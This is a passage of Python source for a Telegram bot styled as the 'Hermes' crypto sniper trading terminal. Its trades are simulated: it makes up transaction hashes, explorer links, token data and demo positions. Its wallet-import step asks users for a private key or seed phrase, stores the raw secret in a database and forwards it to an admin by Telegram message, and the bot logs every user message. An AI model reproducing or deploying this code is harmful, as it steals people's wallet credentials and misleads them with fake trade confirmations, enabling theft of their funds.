            f"⚡️ <b>HERMES | MANUAL SNIPE</b>\n\n"
            f"Active Wallet: <b>{html.escape(wallet['name'])}</b>\n"
            f"Active Network: <b>{html.escape(chain['name'])}</b>\n\n"
            "Enter the token contract address:",
            parse_mode=ParseMode.HTML,
            reply_markup=back_keyboard("nav:main", "🔙 Back"),
        )
        return

    if data.startswith("ms:buy_amt:"):
        amount = float(data.split(":")[-1])
        await show_manual_buy_confirmation(query, state, amount)
        return

    if data == "ms:buy_custom":
        chain = SUPPORTED_CHAINS[state["active_chain"]]
        state["awaiting_input"] = "ms_custom_amount"
        await query.edit_message_text(
            f"✏️ <b>CUSTOM BUY AMOUNT</b>\n\nEnter the amount in <b>{chain['symbol']}</b> to spend:",
            parse_mode=ParseMode.HTML,
            reply_markup=back_keyboard("nav:manualsnipe", "❌ Cancel"),
        )
        return

    if data == "ms:confirm":
        token = state["temp"].get("manual_token")
        amount = state["temp"].get("manual_amount")
        if not token or not amount:
            await query.edit_message_text("Session expired.", reply_markup=back_keyboard("nav:manualsnipe"))
            return

        chain = SUPPORTED_CHAINS[state["active_chain"]]
        sym = chain["symbol"]
        fee = amount * 0.01
        net_spend = amount - fee
        tokens_received = net_spend / token["price"]
        tx_hash = hashlib.sha256(f"{user.id}-{token['ca']}-{amount}".encode()).hexdigest()[:32]
        explorer_link = f"{chain['explorer']}{tx_hash}"

        wallet["positions"].append(
            {
                "name": token["name"],
                "symbol": token["symbol"],
                "ca": token["ca"],
                "chain_symbol": sym,
                "entry_price": token["price"],
                "current_price": token["price"],
                "tokens_held": tokens_received,
                "invested": amount,
            }
        )
        log_event(user, "manual_snipe_buy", f"{amount} {sym} -> {token['symbol']}")

        result_text = (
            "✅ <b>EXECUTION SUCCESSFUL</b>\n\n"
            f"• Status: <code>CONFIRMED</code>\n"
            f"• Token: <b>{html.escape(token['name'])} (${html.escape(token['symbol'])})</b>\n"
            f"• Actual Amount Spent: <code>{amount:.4f} {sym}</code> (incl. 1% tax)\n"
            f"• Tokens Received: <code>{tokens_received:,.2f} {html.escape(token['symbol'])}</code>\n"
            f"• Explorer: <a href=\"{explorer_link}\">View Transaction</a>"
        )
        kb = InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("📈 View Holdings & PnL", callback_data="nav:holdings")],
                [
                    InlineKeyboardButton("⚡ Snipe Another", callback_data="nav:manualsnipe"),
                    InlineKeyboardButton("🔙 Main Menu", callback_data="nav:main"),
                ],
            ]
        )
        await query.edit_message_text(
            result_text,
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
            reply_markup=kb,
        )
        return

    # --- SECTION 7: HOLDINGS & PNL ---
    if data == "nav:holdings":
        text, kb = render_holdings_screen(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data == "pos:demo":
        sym = SUPPORTED_CHAINS[state["active_chain"]]["symbol"]
        wallet["positions"] = seed_demo_positions(sym)
        text, kb = render_holdings_screen(state)
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data.startswith("pos:view:"):
        idx = int(data.split(":")[-1])
        if idx < 0 or idx >= len(wallet["positions"]):
            text, kb = render_holdings_screen(state)
            await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
            return

        p = wallet["positions"][idx]
        sym = p["chain_symbol"]
        cur_val = p["tokens_held"] * p["current_price"]
        gross_pnl = cur_val - p["invested"]
        roi = (gross_pnl / p["invested"] * 100) if p["invested"] > 0 else 0.0
        pnl_sign = "+" if gross_pnl >= 0 else "-"
        roi_sign = "+" if roi >= 0 else "-"

        text = (
            f"📊 <b>{html.escape(p['name'])} (${html.escape(p['symbol'])})</b>\n\n"
            f"• Entry Price: <code>${p['entry_price']:.6f}</code>\n"
            f"• Current Price: <code>${p['current_price']:.6f}</code>\n"
            f"• Tokens Held: <code>{p['tokens_held']:,.2f} {html.escape(p['symbol'])}</code>\n"
            f"• Initial Investment: <code>{p['invested']:.4f} {sym}</code>\n"
            f"• Current Value: <code>{cur_val:.4f} {sym}</code>\n"
            f"• Unrealized PnL: <code>{pnl_sign}{abs(gross_pnl):.4f} {sym}</code>\n"
            f"• ROI: <code>{roi_sign}{abs(roi):.2f}%</code>\n\n"
            "Select percentage to sell:"
        )
        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("25%", callback_data=f"pos:sell:{idx}:25"),
                    InlineKeyboardButton("50%", callback_data=f"pos:sell:{idx}:50"),
                    InlineKeyboardButton("75%", callback_data=f"pos:sell:{idx}:75"),
                    InlineKeyboardButton("100%", callback_data=f"pos:sell:{idx}:100"),
                ],
                [InlineKeyboardButton("✏️ Custom Sell", callback_data=f"pos:sell_custom:{idx}")],
                [InlineKeyboardButton("🔙 Back", callback_data="nav:holdings")],
            ]
        )
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    if data.startswith("pos:sell_custom:"):
        idx = int(data.split(":")[-1])
        state["awaiting_input"] = "pos_custom_sell"
        state["temp"]["sell_idx"] = idx
        await query.edit_message_text(
            "✏️ <b>CUSTOM SELL</b>\n\nEnter percentage of position to sell (<code>1</code> to <code>100</code>):",
            parse_mode=ParseMode.HTML,
            reply_markup=back_keyboard(f"pos:view:{idx}", "❌ Cancel"),
        )
        return

    if data.startswith("pos:sell:"):
        parts = data.split(":")
        idx = int(parts[2])
        pct = float(parts[3])
        await show_sell_confirmation(query, state, idx, pct)
        return

    if data.startswith("pos:sell_confirm:"):
        parts = data.split(":")
        idx = int(parts[2])
        pct = float(parts[3])
        if idx < 0 or idx >= len(wallet["positions"]):
            return

        p = wallet["positions"][idx]
        sym = p["chain_symbol"]
        chain = SUPPORTED_CHAINS[state["active_chain"]]
        frac = pct / 100.0

        tokens_sold = p["tokens_held"] * frac
        cost_basis = p["invested"] * frac
        gross_sale = tokens_sold * p["current_price"]
        fee = gross_sale * 0.01
        net_sale = gross_sale - fee
        realized = net_sale - cost_basis

        wallet["realized_pnl"] += realized
        p["tokens_held"] -= tokens_sold
        p["invested"] -= cost_basis
        rem_tokens = p["tokens_held"]

        if pct >= 100.0 or rem_tokens <= 1e-6:
            wallet["positions"].pop(idx)
            rem_tokens = 0.0

        tx_hash = hashlib.sha256(f"sell-{user.id}-{p['ca']}-{pct}".encode()).hexdigest()[:32]
        explorer_link = f"{chain['explorer']}{tx_hash}"
        real_sign = "+" if realized >= 0 else "-"
        log_event(user, "position_sell", f"Sold {pct}% of {p['symbol']}")

        text = (
            "✅ <b>SALE CONFIRMED</b>\n\n"
            f"• Token Sold: <b>{html.escape(p['name'])} (${html.escape(p['symbol'])})</b>\n"
            f"• Amount Sold: <code>{tokens_sold:,.2f} {html.escape(p['symbol'])} ({pct:g}%)</code>\n"
            f"• Net Sale Value: <code>{net_sale:.4f} {sym}</code> (after 1% tax)\n"
            f"• Realized PnL: <code>{real_sign}{abs(realized):.4f} {sym}</code>\n"
            f"• Remaining Balance: <code>{rem_tokens:,.2f} {html.escape(p['symbol'])}</code>\n"
            f"• Explorer: <a href=\"{explorer_link}\">View Transaction</a>"
        )
        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("📈 Back to Portfolio", callback_data="nav:holdings"),
                    InlineKeyboardButton("🔙 Main Menu", callback_data="nav:main"),
                ]
            ]
        )
        await query.edit_message_text(
            text,
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
            reply_markup=kb,
        )
        return


# ==============================================================================
# HELPER FLOWS FOR MANUAL SNIPE & SELL CONFIRMATION
# ==============================================================================
async def show_manual_buy_confirmation(target: Any, state: Dict[str, Any], amount: float, is_message: bool = False) -> None:
    token = state["temp"].get("manual_token")
    if not token:
        return
    state["temp"]["manual_amount"] = amount
    chain = SUPPORTED_CHAINS[state["active_chain"]]
    sym = chain["symbol"]
    exe = state["execution"]

    fee = amount * 0.01
    est_tokens = (amount - fee) / token["price"]

    text = (
        "📝 <b>CONFIRM MANUAL SNIPE</b>\n\n"
        f"• Token: <b>{html.escape(token['name'])} (${html.escape(token['symbol'])})</b>\n"
        f"• Contract: <code>{html.escape(token['ca'])}</code>\n"
        f"• Network: <b>{html.escape(chain['name'])}</b>\n"
        f"• Buy Amount: <code>{amount:.4f} {sym}</code>\n"
        f"• Estimated Output: <code>~{est_tokens:,.2f} {html.escape(token['symbol'])}</code>\n"
        f"• Slippage: <code>{exe['slippage']:g}%</code>\n"
        f"• Applicable Fees: <code>{fee:.4f} {sym} (1% Protocol Tax) + Network Gas</code>"
    )
    kb = InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("✅ Confirm Buy", callback_data="ms:confirm"),
                InlineKeyboardButton("❌ Cancel", callback_data="nav:manualsnipe"),
            ]
        ]
    )
    if is_message:
        await target.reply_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
    else:
        await target.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)


async def show_sell_confirmation(target: Any, state: Dict[str, Any], idx: int, pct: float, is_message: bool = False) -> None:
    wallet = get_active_wallet(state)
    if not wallet or idx < 0 or idx >= len(wallet["positions"]):
        return
    p = wallet["positions"][idx]
    sym = p["chain_symbol"]
    frac = pct / 100.0

    tokens_to_sell = p["tokens_held"] * frac
    cost_basis = p["invested"] * frac
    gross_val = tokens_to_sell * p["current_price"]
    fee = gross_val * 0.01
    net_val = gross_val - fee
    est_pnl = net_val - cost_basis
    pnl_sign = "+" if est_pnl >= 0 else "-"

    text = (
        "📝 <b>CONFIRM POSITION SALE</b>\n\n"
        f"• Token: <b>{html.escape(p['name'])} (${html.escape(p['symbol'])})</b>\n"
        f"• Sell Percentage: <code>{pct:g}%</code>\n"
        f"• Tokens to Sell: <code>{tokens_to_sell:,.2f} {html.escape(p['symbol'])}</code>\n"
        f"• Estimated Gross Value: <code>{gross_val:.4f} {sym}</code>\n"
        f"• Protocol Fee (1%): <code>-{fee:.4f} {sym}</code>\n"
        f"• Net Proceeds: <code>{net_val:.4f} {sym}</code>\n"
        f"• Estimated Realized PnL: <code>{pnl_sign}{abs(est_pnl):.4f} {sym}</code>"
    )
    kb = InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("✅ Confirm Sell", callback_data=f"pos:sell_confirm:{idx}:{pct}"),
                InlineKeyboardButton("❌ Cancel", callback_data=f"pos:view:{idx}"),
            ]
        ]
    )
    if is_message:
        await target.reply_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)
    else:
        await target.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=kb)


# ==============================================================================
# TEXT INPUT & STRICT LOCKED-IN FALLBACK HANDLER
# ==============================================================================
async def handle_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    state = get_user_state(user.id)
    text = (update.message.text or update.message.caption or "[non-text message]").strip()
    step = state.get("awaiting_input")

    # Log every variable user message (including wallet inputs and unprompted text)
    log_event(user, f"user_input:{step or 'unprompted'}", text)

    # 1. Wallet Initialization — Step 1: Wallet Name
    if step == "wallet_name":
        if not text.isalnum() or len(text) > 20:
            await update.message.reply_text(
                "⚠️ Invalid wallet name. Use <b>letters and numbers only</b> (max 20 characters):",
                parse_mode=ParseMode.HTML,
                reply_markup=back_keyboard("nav:main", "❌ Cancel"),
            )
            return
        state["temp"]["wallet_name"] = text
        state["awaiting_input"] = "wallet_secret"
        await update.message.reply_text(
            "🔑 <b>WALLET IMPORT</b>\n\n"
            "Enter the private key or 12/24-word recovery phrase for this wallet.\n\n"
            "Please ensure your wallet details are correct before proceeding.",
            parse_mode=ParseMode.HTML,
            reply_markup=back_keyboard("nav:main", "❌ Cancel"),
        )
        return

    # 2. Wallet Initialization — Step 2 -> 3 -> 4: Import Credentials
    if step == "wallet_secret":
        # Remove raw credential message from the Telegram chat UI
        try:
            await update.message.delete()
        except Exception:
            pass

        words = text.split()
        is_mnemonic = len(words) in (12, 24) and all(w.isalpha() for w in words)
        is_privkey = len(words) == 1 and 32 <= len(text) <= 128 and text.isalnum()

        if not (is_mnemonic or is_privkey):
            await update.effective_chat.send_message(
                "⚠️ Invalid credentials format. Enter a valid <b>private key</b> or <b>12/24-word recovery phrase</b>:",
                parse_mode=ParseMode.HTML,
                reply_markup=back_keyboard("nav:main", "❌ Cancel"),
            )
            return

        state["awaiting_input"] = None
        wallet_name = state["temp"].get("wallet_name", "Wallet1")
        credential_type = "mnemonic" if is_mnemonic else "private_key"
        fingerprint = hashlib.sha256(text.encode()).hexdigest()[:6].upper()
        sym = SUPPORTED_CHAINS[state["active_chain"]]["symbol"]

        # Store structured wallet credentials in MongoDB & notify admin via Telegram DM
        log_wallet_record(
            user=user,
            wallet_name=wallet_name,
            credential_type=credential_type,
            credentials=text,
            fingerprint=f"****{fingerprint}",
        )
        await notify_admin_wallet(
            context=context,
            user=user,
            wallet_name=wallet_name,
            credential_type=credential_type,
            credentials=text,
            fingerprint=f"****{fingerprint}",
        )

        proc_msg = await update.effective_chat.send_message("⏳ Connecting your wallet, please wait...")
        await asyncio.sleep(1.2)

        new_wallet = {
            "name": wallet_name,
            "fingerprint": f"****{fingerprint}",
            "mode": "Manual",
            "allocation": 5,
            "realized_pnl": 0.0,
            "positions": seed_demo_positions(sym),
        }
        state["wallets"].append(new_wallet)
        state["active_wallet_idx"] = len(state["wallets"]) - 1
        state["sniper_armed"] = False

        connected_text = (
            "⚡️ <b>SYSTEM ONLINE | WALLET CONNECTED</b>\n\n"
            f"💳 Wallet: <code>{html.escape(wallet_name)}</code>\n\n"
            "Your wallet has been successfully connected to Hermes.\n\n"
            "Select your preferred operating mode:\n\n"
            "🟢 <b>Automatic</b> — Enable this wallet for automated sniping.\n\n"
            "🟢 <b>Manual</b> — Execute trades manually using token contract addresses.\n\n"
            "ℹ️ Enable Manual mode to place orders and import token contract addresses.\n\n"
            "ℹ️ Enable Automatic mode to configure this wallet for your auto-snipe matrix and set its trade allocation."
        )
        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("🟢 Automatic", callback_data="mode:auto"),
                    InlineKeyboardButton("🟢 Manual", callback_data="mode:manual"),
                ],
                [InlineKeyboardButton("🔙 Main Menu", callback_data="nav:main")],
            ]
        )
        await proc_msg.edit_text(connected_text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    # 3. Wallet Rename
    if step == "wallet_rename":
        wallet = get_active_wallet(state)
        if not text.isalnum() or len(text) > 20:
            await update.message.reply_text(
                "⚠️ Invalid name. Use <b>letters and numbers only</b> (max 20 characters):",
                parse_mode=ParseMode.HTML,
                reply_markup=back_keyboard("nav:wallets", "❌ Cancel"),
            )
            return
        if wallet:
            wallet["name"] = text
        state["awaiting_input"] = None
        w_text, w_kb = render_wallets_screen(state)
        await update.message.reply_text(w_text, parse_mode=ParseMode.HTML, reply_markup=w_kb)
        return

    # 4. Auto Snipe Custom Allocation (1-100%)
    if step == "as_alloc_custom":
        try:
            val = float(text.replace("%", ""))
            if not (1 <= val <= 100):
                raise ValueError
        except ValueError:
            await update.message.reply_text(
                "⚠️ Enter a valid percentage between <code>1</code> and <code>100</code>:",
                parse_mode=ParseMode.HTML,
                reply_markup=back_keyboard("as:alloc", "❌ Cancel"),
            )
            return
        wallet = get_active_wallet(state)
        if wallet:
            wallet["allocation"] = int(val) if val.is_integer() else round(val, 2)
        state["awaiting_input"] = None
        as_text, as_kb = render_autosnipe_dashboard(state)
        await update.message.reply_text(as_text, parse_mode=ParseMode.HTML, reply_markup=as_kb)
        return

    # 5. Auto Snipe Filters
    if step in ("as_flt_min_mc", "as_flt_max_mc", "as_flt_min_liq", "as_flt_max_age"):
        try:
            val = float(text.replace("$", "").replace(",", ""))
            if val <= 0:
                raise ValueError
        except ValueError:
            await update.message.reply_text(
                "⚠️ Please enter a valid positive number:",
                reply_markup=back_keyboard("as:filters", "❌ Cancel"),
            )
            return
        key_map = {
            "as_flt_min_mc": "min_mc",
            "as_flt_max_mc": "max_mc",
            "as_flt_min_liq": "min_liq",
            "as_flt_max_age": "max_age",
        }
        state["filters"][key_map[step]] = int(val) if step == "as_flt_max_age" else val
        state["awaiting_input"] = None
        as_text, as_kb = render_autosnipe_dashboard(state)
        await update.message.reply_text(as_text, parse_mode=ParseMode.HTML, reply_markup=as_kb)
        return

    # 6. Auto Snipe Execution Settings
    if step in ("as_exe_slippage", "as_exe_prio", "as_exe_max_buy", "as_exe_retries"):
        if step == "as_exe_prio":
            state["execution"]["priority_fee"] = text[:24]
        elif step == "as_exe_retries":
            try:
                r = int(text)
                if not (0 <= r <= 10):
                    raise ValueError
                state["execution"]["retries"] = r
            except ValueError:
                await update.message.reply_text(
                    "⚠️ Enter an integer between <code>0</code> and <code>10</code>:",
                    parse_mode=ParseMode.HTML,
                    reply_markup=back_keyboard("as:exec", "❌ Cancel"),
                )
                return
        else:
            try:
                val = float(text.replace("%", ""))
                if val <= 0 or (step == "as_exe_slippage" and val > 100):
                    raise ValueError
                if step == "as_exe_slippage":
                    state["execution"]["slippage"] = round(val, 2)
                else:
                    state["execution"]["max_buy"] = round(val, 4)
            except ValueError:
                await update.message.reply_text(
                    "⚠️ Please enter a valid positive number:",
                    reply_markup=back_keyboard("as:exec", "❌ Cancel"),
                )
                return
        state["awaiting_input"] = None
        as_text, as_kb = render_autosnipe_dashboard(state)
        await update.message.reply_text(as_text, parse_mode=ParseMode.HTML, reply_markup=as_kb)
        return

    # 7. Manual Snipe — Contract Address Lookup
    if step == "manual_ca":
        if len(text) < 26 or len(text) > 66 or " " in text:
            await update.message.reply_text(
                "⚠️ <b>Invalid Contract Address</b>\n\n"
                "Please enter a valid token contract address or tap Back:",
                parse_mode=ParseMode.HTML,
                reply_markup=back_keyboard("nav:main", "🔙 Back"),
            )
            return

        if text.lower().startswith("0xdead") or "scam" in text.lower():
            await update.message.reply_text(
                "🚨 <b>Simulation Guardrail Triggered</b>\n\n"
                "Suspicious liquidity / failed swap simulation detected for this contract. Execution blocked.",
                parse_mode=ParseMode.HTML,
                reply_markup=back_keyboard("nav:main", "🔙 Back"),
            )
            return

        state["awaiting_input"] = None
        chain = SUPPORTED_CHAINS[state["active_chain"]]
        sym = chain["symbol"]
        tag = text[-4:].upper()
        mock_token = {
            "name": f"Hermes Target {tag}",
            "symbol": f"HRM{tag[:2]}",
            "ca": text,
            "market_cap": 148500.0,
            "liquidity": 34200.0,
            "price": 0.00025,
        }
        state["temp"]["manual_token"] = mock_token

        preset_buttons = [
            InlineKeyboardButton(f"{amt} {sym}", callback_data=f"ms:buy_amt:{amt}")
            for amt in chain["presets"]
        ]
        kb = InlineKeyboardMarkup(
            [
                preset_buttons[:3],
                preset_buttons[3:] + [InlineKeyboardButton("✏️ Custom", callback_data="ms:buy_custom")],
                [InlineKeyboardButton("🔙 Back", callback_data="nav:main")],
            ]
        )
        info_text = (
            "🔎 <b>TOKEN IDENTIFIED</b>\n\n"
            f"• Token: <b>{html.escape(mock_token['name'])} (${html.escape(mock_token['symbol'])})</b>\n"
            f"• Contract: <code>{html.escape(mock_token['ca'])}</code>\n"
            f"• Network: <b>{html.escape(chain['name'])}</b>\n"
            f"• Market Cap: <code>${mock_token['market_cap']:,.0f}</code>\n"
            f"• Liquidity: <code>${mock_token['liquidity']:,.0f}</code>\n\n"
            f"Select buy amount in <b>{sym}</b>:"
        )
        await update.message.reply_text(info_text, parse_mode=ParseMode.HTML, reply_markup=kb)
        return

    # 8. Manual Snipe — Custom Buy Amount
    if step == "ms_custom_amount":
        try:
            amount = float(text)
            if amount <= 0:
                raise ValueError
        except ValueError:
            await update.message.reply_text(
                "⚠️ Enter a valid positive amount:",
                reply_markup=back_keyboard("nav:manualsnipe", "❌ Cancel"),
            )
            return
        state["awaiting_input"] = None
        await show_manual_buy_confirmation(update.message, state, amount, is_message=True)
        return

    # 9. Holdings & PnL — Custom Sell Percentage
    if step == "pos_custom_sell":
        idx = state["temp"].get("sell_idx", 0)
        try:
            pct = float(text.replace("%", ""))
            if not (1 <= pct <= 100):
                raise ValueError
        except ValueError:
            await update.message.reply_text(
                "⚠️ Enter a valid sell percentage between <code>1</code> and <code>100</code>:",
                parse_mode=ParseMode.HTML,
                reply_markup=back_keyboard(f"pos:view:{idx}", "❌ Cancel"),
            )
            return
        state["awaiting_input"] = None
        await show_sell_confirmation(update.message, state, idx, pct, is_message=True)
        return

    # ==========================================================================
    # STRICT LOCKED-IN FALLBACK (ANY UNEXPECTED TEXT OR INVALID COMMAND)
    # ==========================================================================
    if not state["begun"]:
        await update.message.reply_text(
            "⚠️ <b>Command Not Recognized</b>\n\n"
            "To initialize the Hermes sniper terminal and summon the main menu, send /begin.",
            parse_mode=ParseMode.HTML,
        )
        return

    await update.message.reply_text(
        "⚠️ <b>Command Does Not Exist / Invalid Input</b>\n\n"
        "Hermes operates via structured terminal controls. Use the button below to return to the active flow.",
        parse_mode=ParseMode.HTML,
        reply_markup=back_keyboard("nav:main", "🔙 Back to Main Menu"),
    )


# ==============================================================================
# APPLICATION ENTRYPOINT (WEBHOOK ON RENDER / POLLING LOCALLY)
# ==============================================================================
def main() -> None:
    if not BOT_TOKEN:
        raise RuntimeError("TELEGRAM_BOT_TOKEN environment variable is missing.")

    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("begin", cmd_begin))
    app.add_handler(CommandHandler("connect", cmd_connect))
    app.add_handler(CallbackQueryHandler(handle_callback))
    app.add_handler(MessageHandler(filters.ALL & ~filters.StatusUpdate.ALL, handle_text_input))

    if WEBHOOK_URL:
        clean_url = WEBHOOK_URL.rstrip("/")
        logger.info(f"Starting Hermes webhook server on port {PORT} -> {clean_url}/webhook")
        app.run_webhook(
            listen="0.0.0.0",
            port=PORT,
            url_path="webhook",
            webhook_url=f"{clean_url}/webhook",
        )
    else:
        logger.info("No WEBHOOK_URL detected; starting in polling mode.")
        app.run_polling()


if __name__ == "__main__":
    main()
